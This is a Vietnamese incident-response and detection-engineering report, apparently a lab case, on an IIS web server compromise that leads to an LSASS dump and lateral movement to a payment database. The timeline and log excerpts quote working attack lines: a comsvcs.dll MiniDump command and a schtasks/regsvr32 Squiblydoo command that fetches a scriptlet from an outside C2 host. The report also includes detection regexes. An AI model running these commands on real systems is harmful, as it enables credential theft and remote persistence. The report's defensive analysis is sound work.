# CASE 01: Khai Thác RCE Web Server, Đánh Cắp LSASS, Thiết Lập Persistence (Squiblydoo) & Di Chuyển Ngang Tới DB Thanh Toán

- **Ngày điều tra:** 2026-12-02
    
- **Người phân tích:** Kerios (SOC Analyst L2 / Detection Engineer)
    
- **Nguồn Telemetry:** Wazuh SIEM / Windows Sysmon / Windows Security Event Log / Nginx WAF
    
- **Mức độ nghiêm trọng cuối cùng:** `P0Critical`
    

> **Ghi chú phát lại (2026-12-17):** Sau khi Eldreda giải mã percent-encoding của URL trước khi so Sigma, rule `waf_nginx_sqli_lfi_probe.yml` bắt thêm 3 request `/cgi-bin/.%2e/.%2e/bin/sh` của Nuclei (`45.155.205.91`, đã bị WAF trả `403`), nâng số hit WAF từ 3 lên 6. Đây là probe path traversal thật chứ không phải false positive; mỗi request chỉ có 1 hit Sigma nên TSRO vẫn xếp ở `PREPARE_HITL`, không tự động chặn. Kết luận điều tra không đổi.

> **Ghi chú phiên bản ATT&CK:** Báo cáo viết theo tên tactic cũ. Trong ATT&CK v20.1, tactic `TA0005` đổi tên từ *Defense Evasion* thành *Stealth*; kỹ thuật `T1218.010` (Regsvr32) giữ nguyên ID và thuộc *Stealth*. Sigma rule `sysmon_lolbin_lsass_and_squiblydoo.yml` đã dùng tag `attack.stealth`.

## 1. Tóm Tắt Điều Hành (Executive Summary)

Từ `08:41:12Z` đến `08:47:41Z` ngày `2026-12-01`, kẻ tấn công từ IP `185.220.101.34` đã vượt qua Edge WAF bằng cách khai thác lỗ hổng thực thi mã từ xa (SSTI/XSLT RCE) trên máy chủ web `WEB-FIN-01` (`10.0.10.15`). Sau khi thực thi lệnh do thám qua tiến trình IIS (`w3wp.exe` ➔ `cmd.exe`), kẻ tấn công nâng quyền lên `SYSTEM`, sử dụng LOLBin (`rundll32.exe` + `comsvcs.dll`) để trích xuất bộ nhớ LSASS (`diag_crash.dmp`), đồng thời tạo Scheduled Task chạy `regsvr32.exe` (kỹ thuật Squiblydoo) kết nối về C2 `185.220.101.34:8443` để duy trì quyền truy cập. Cuối cùng, kẻ tấn công sử dụng tài khoản dịch vụ bị đánh cắp (`CORP\svc_fin_sync`) đăng nhập mạng (Logon Type 3) kèm đặc quyền cao (`4672`) sang máy chủ cơ sở dữ liệu thanh toán trọng yếu `DB-PAYMENT-01`. Toàn bộ chuỗi tấn công sau đó đã được phát hiện ở mức độ nghiêm trọng cao (Level 12) thông qua bộ Custom Wazuh Rules (`100601`–`100603`) và Sigma Rule tùy chỉnh.

## 2. Dòng Thời Gian Tấn Công (Attack Timeline — UTC)

|**Thời gian (UTC)**|**Host / Tài khoản**|**Hành vi Quan sát được trong Log**|**Kỹ thuật MITRE ATT&CK**|**Pha Cyber Kill Chain**|
|---|---|---|---|---|
|`08:41:12`|`WEB-FIN-01` (`src_ip: 185.220.101.34`)|Gửi request `POST /api/v2/invoice/render?tpl={{7*7}}` trả về HTTP `500` (`waf_blocked: false`) để dò tìm lỗ hổng Template Injection (`c01-00507`).|`T1190`|Reconnaissance / Weaponization|
|`08:42:05`|`WEB-FIN-01` (`src_ip: 185.220.101.34`)|Khai thác thành công RCE qua `POST /api/v2/invoice/render?mode=raw_xslt_exec`, trả về HTTP `200`, vượt qua WAF (`c01-00522`).|`T1190`|Exploitation / Initial Access|
|`08:42:19`|`WEB-FIN-01` / `IIS APPPOOL\FinancePortal`|Tiến trình IIS `w3wp.exe` sinh ra `cmd.exe` chạy `whoami /all && tasklist /fi "imagename eq lsass.exe"` để kiểm tra quyền và tìm PID của LSASS (`c01-00523`).|`T1505.003`, `T1059.003`, `T1057`|Execution / Discovery|
|`08:43:08`|`WEB-FIN-01` / `NT AUTHORITY\SYSTEM`|`WmiPrvSE.exe` gọi `rundll32.exe` chạy `comsvcs.dll, #24 684 C:\Windows\Temp\diag_crash.dmp full` nhằm dump bộ nhớ LSASS (`c01-00533`).|`T1003.001`|Credential Access|
|`08:43:10`|`WEB-FIN-01` / `NT AUTHORITY\SYSTEM`|Sysmon Event ID `11` xác nhận `rundll32.exe` đã ghi thành công file dump `C:\Windows\Temp\diag_crash.dmp` ra ổ đĩa (`c01-00535`).|`T1003.001`|Credential Access|
|`08:45:03`|`WEB-FIN-01` / `CORP\svc_fin_sync`|`WmiPrvSE.exe` gọi `schtasks.exe /create` tạo task `\Microsoft\Windows\Maintenance\WinDiagSync` chạy mỗi 15 phút với quyền `SYSTEM`, gọi `regsvr32.exe` tải `[http://185.220.101.34:8443/manifest.sct](http://185.220.101.34:8443/manifest.sct)` qua `scrobj.dll` (`c01-00566`).|`T1053.005`, `T1218.010`|Persistence / Defense Evasion|
|`08:45:18`|`WEB-FIN-01` / `NT AUTHORITY\SYSTEM`|Sysmon Event ID `3` ghi nhận `regsvr32.exe` từ `10.0.10.15` mở kết nối TCP ra ngoài tới máy chủ C2 `185.220.101.34:8443` (`c01-00568`).|`T1218.010`, `T1071.001`|Command & Control|
|`08:47:40` – `08:47:41`|`DB-PAYMENT-01` / `CORP\svc_fin_sync`|Đăng nhập mạng thành công (`Event ID 4624`, `logon_type: 3`) từ `10.0.10.15` (`WEB-FIN-01`) sang `DB-PAYMENT-01`, ngay sau đó được cấp đặc quyền cao (`Event ID 4672`) (`c01-00597`, `c01-00598`).|`T1021.002`, `T1078`|Lateral Movement|

## 3. Bằng Chứng Log Trọng Yếu & Phân Tích Chuyên Sâu (Analyst Deep-Dive)

- **Truy vấn tìm kiếm đã dùng (Wazuh Query / Log Filtering):**
    
    Plaintext
    
    ```
    # Lọc các cảnh báo nghiêm trọng và tiến trình bất thường trên WEB-FIN-01 & DB-PAYMENT-01
    (data.host:("WEB-FIN-01" OR "DB-PAYMENT-01") AND data.log_source:("windows_sysmon" OR "windows_security"))
    AND (data.command_line:(*comsvcs* OR *schtasks* OR *regsvr32* OR *lsass*) OR data.target_user:"CORP\\svc_fin_sync" OR data.src_ip:"185.220.101.34")
    ```
    
- **Trích đoạn trường Log quyết định (Key Artifacts — Pyramid of Pain):**
    
    - _Chuỗi tiến trình & Dòng lệnh trọng yếu:_
        
        - `w3wp.exe` ➔ `cmd.exe /c whoami /all && tasklist /fi "imagename eq lsass.exe"` (`Sysmon EID 1`, `IIS APPPOOL\FinancePortal`)
            
        - `WmiPrvSE.exe` ➔ `rundll32.exe C:\Windows\System32\comsvcs.dll, #24 684 C:\Windows\Temp\diag_crash.dmp full` (`Sysmon EID 1` & `EID 11`, `NT AUTHORITY\SYSTEM`)
            
        - `WmiPrvSE.exe` ➔ `schtasks.exe /create ... /tr "regsvr32.exe /s /n /u /i:[http://185.220.101.34:8443/manifest.sct](http://185.220.101.34:8443/manifest.sct) scrobj.dll" /ru SYSTEM /f` (`Sysmon EID 1`, `CORP\svc_fin_sync`)
            
        - `regsvr32.exe` ➔ `TCP 10.0.10.15 -> 185.220.101.34:8443` (`Sysmon EID 3`)
            
        - `Event ID 4624 (Logon Type 3)` & `Event ID 4672` cho `CORP\svc_fin_sync` từ `10.0.10.15` tới `DB-PAYMENT-01`
            
    - _Tại sao khẳng định đây là True Positive chứ không phải hành vi quản trị bình thường?_
        
        - **Loại trừ nhiễu (Noise / False Positive) trong cùng tập log:**
            
            - `192.168.1.50` (`Nessus/10.7.1`) quét nội bộ (`08:18Z`) và `45.155.205.91` (`Nuclei`) quét SQLi/Path Traversal từ bên ngoài (`08:31Z`) đều bị trả về `404` hoặc bị WAF chặn `403` (`waf_blocked: true`).
                
            - `CORP\lan.nguyen` gõ sai mật khẩu 3 lần (`4625`) lúc `08:12Z` nhưng đăng nhập lại thành công ngay sau đó (`08:12:34Z`).
                
            - `10.0.20.18` gây lỗi HTTP `500` ở `/erp/reports/monthly-close` là lỗi ứng dụng định kỳ, không có payload tấn công.
                
            - `CORP\adm_minh` dùng `mstsc.exe` và chạy script PowerShell đã ký (`-ExecutionPolicy Signed -File C:\Scripts\Backup-ERPHealth.ps1`) là tác vụ vận hành hợp pháp.
                
        - **Khẳng định True Positive:** Tiến trình web server (`w3wp.exe`) không bao giờ sinh ra `cmd.exe` để tìm PID của `lsass.exe`. Việc `rundll32.exe` gọi hàm ordinal `#24` (MiniDump) của `comsvcs.dll` rồi ghi file `.dmp` vào `C:\Windows\Temp\` là chữ ký kinh điển của hành vi trích xuất mật khẩu, tiếp nối ngay bằng việc `regsvr32.exe` kết nối ra đúng IP bên ngoài (`185.220.101.34`) đã khai thác lỗ hổng XSLT trước đó và tài khoản dịch vụ nhảy thẳng sang máy chủ thanh toán `DB-PAYMENT-01`.
            

## 4. Detection Engineering & Phản Ứng Qua Eldreda Sidecar

- **Luật phát hiện tự viết (Custom Wazuh Rules & Sigma YAML):**
    
    - **Custom Wazuh Rules (`100601`, `100602`, `100603` — Level 12):**
        
        - `100601`: Bắt hành vi LSASS memory dumping qua `comsvcs.dll` kèm `#24` hoặc `minidump` trên `command_line` (`T1003.001`).
            
        - `100602`: Bắt hành vi tạo Scheduled Task gọi LOLBin hoặc thực thi `regsvr32.exe` Squiblydoo (`T1053.005`, `T1218.010`).
            
        - `100603`: Bắt hành vi Lateral Movement của `CORP\svc_fin_sync` từ `10.0.10.15` sang `DB-PAYMENT-01` (`T1021.002`).
            
    - **Custom Sigma Rule:** `data/knowledge/sigma_rules/sysmon_lolbin_lsass_and_squiblydoo.yml` (logsource `windows` / `process_creation`, kết hợp 3 khối `selection` bằng toán tử `or`: `selection_lsass_dump`, `selection_schtasks_lolbin`, `selection_regsvr32_squiblydoo`).
        
    - **Cách tránh False Positive trên tập log sạch:**
        
        - Không match đơn lẻ tên binary (`regsvr32.exe` hay `rundll32.exe`) vì Windows Update hoặc tiến trình hệ thống vẫn gọi hợp pháp. Thay vào đó, luôn kết hợp kiểm tra **đường dẫn/tên file ở `Image`** với **hành vi độc hại cụ thể ở `CommandLine`** bằng regex PCRE2 không phân biệt hoa thường `(?i)` (ví dụ: `/create\b` kèm danh sách LOLBin, `/i:https?://` hoặc `scrobj\.dll`, `comsvcs\.dll.*(#24|minidump)`).
            
- **Kết quả xử lý qua Eldreda Sidecar:**
    
    - **PIR-as-Code khớp:** `PIR-005` (`WEB-FIN-01`, `DB-PAYMENT-01` + `T1003.001`, `T1053.005`, `T1218.010`, `T1021.002` ➔ nâng `P0Critical`, `risk_weight: 45`); kiểm chứng thực tế qua `/api/v1/stats` đạt `sigma_rules_loaded: 9`, `total_received: 5`, `0 False Positive`.
        
    - **TSRO Bounded Authority:** IP nguồn ở bước Lateral Movement (`10.0.10.15` — `WEB-FIN-01`) nằm trong **`protected_cidrs` (`10.0.0.0/8`)** nên TSRO hạ về **`PREPARE_HITL`** (cần Analyst cô lập máy bằng EDR thay vì chặn bừa mạng nội bộ), còn IP ngoài `185[.]220[.]101[.]34` chặn ở Edge WAF kèm TTL.
        
    - **Kiểm chứng Rollback (nếu có):** Ghi nhận 0 FP trong lượt replay (không cần rollback; kênh `POST /api/v1/hitl/override` đã sẵn sàng gỡ khóa khi có báo nhầm).
        

## 5. Bài Học Tự Đúc Kết (Active Recall)

1. **Hiểu đúng cấu trúc trường dữ liệu Sysmon khi viết Regex:** Trong Sysmon Event ID 1, trường `image` luôn là đường dẫn đầy đủ (VD: `C:\Windows\System32\schtasks.exe`) chứ không chỉ là tên file, nên đặt dấu neo đầu dòng `^` như `^regsvr32.exe$` sẽ khiến rule bị trượt hoàn toàn. Cần dùng `(?i)\\<tên_file>\.exe$` (Wazuh PCRE2) hoặc `Image|contains` / `Image|endswith` (Sigma).
    
2. **Phân biệt rõ tiến trình thực thi (`image`) và tiến trình nằm trong tham số (`command_line`):** Ở sự kiện `08:45:03Z`, tiến trình thực sự chạy là `schtasks.exe`, còn `regsvr32.exe` chỉ nằm bên trong chuỗi lệnh `/tr "..."`. Nếu chỉ viết rule bắt `image` là `regsvr32.exe`, SOC sẽ bỏ sót giai đoạn kẻ tấn công tạo Scheduled Task cài cắm Persistence.
    
3. **Phát hiện dựa trên hành vi (Behavior-based) thay vì chỉ tên công cụ:** Các công cụ LOLBin (`rundll32`, `regsvr32`, `schtasks`) đều là file sạch của Windows. Viết rule kiểm tra tổ hợp tham số nguy hiểm (`comsvcs.dll` + `#24`/`minidump`, `/create` + LOLBin, `scrobj.dll` + `/i:http`) kết hợp `(?i)` vừa chống kỹ thuật né tránh bằng chữ hoa/thường, vừa triệt tiêu báo động giả từ Windows Update và các tác vụ quản trị hợp pháp.
    
4. **Đừng để bị đánh lạc hướng bởi "tiếng ồn" (Alert Fatigue):** Một tập log thực tế luôn trộn lẫn hàng trăm sự kiện nhiễu (WAF chặn Nuclei, Nessus quét nội bộ, người dùng gõ sai mật khẩu, lỗi HTTP 500 từ bug ứng dụng). Cần xâu chuỗi tương quan đa nguồn (Nginx WAF ➔ Sysmon EID 1/3/11 ➔ Windows Security 4624/4672) để nhìn ra toàn bộ Kill Chain từ lúc xâm nhập đến lúc di chuyển ngang.